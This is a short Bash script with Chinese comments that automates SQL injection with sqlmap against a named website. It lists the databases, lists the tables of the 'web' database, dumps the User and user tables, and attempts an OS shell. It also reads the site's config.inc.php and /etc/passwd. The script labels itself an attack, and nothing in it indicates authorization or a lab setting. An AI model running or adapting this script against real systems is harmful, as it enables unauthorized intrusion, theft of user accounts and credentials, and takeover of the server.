#!/bin/bash
# 🎯 使用sqlmap进行自动化SQL注入利用

TARGET="http://51cg1.com/index.php?p=1"
DB="web"

echo "=================================="
echo "🎯 SQLMAP自动化攻击"
echo "=================================="
echo "目标: $TARGET"
echo "数据库: $DB"
echo ""

# 1. 列出所有数据库
echo "[1] 列出所有数据库..."
sqlmap -u "$TARGET" --batch --dbs

# 2. 列出web数据库的所有表
echo ""
echo "[2] 列出$DB数据库的表..."
sqlmap -u "$TARGET" --batch -D "$DB" --tables

# 3. 尝试导出User表
echo ""
echo "[3] 导出User表..."
sqlmap -u "$TARGET" --batch -D "$DB" -T User --dump

# 4. 尝试导出user表
echo ""
echo "[4] 导出user表..."
sqlmap -u "$TARGET" --batch -D "$DB" -T user --dump

# 5. 尝试获取shell
echo ""
echo "[5] 尝试获取OS shell..."
sqlmap -u "$TARGET" --batch --os-shell

# 6. 读取配置文件
echo ""
echo "[6] 读取配置文件..."
sqlmap -u "$TARGET" --batch --file-read="/var/www/html/config.inc.php"
sqlmap -u "$TARGET" --batch --file-read="/etc/passwd"

echo ""
echo "=================================="
echo "✅ sqlmap攻击完成"
echo "=================================="
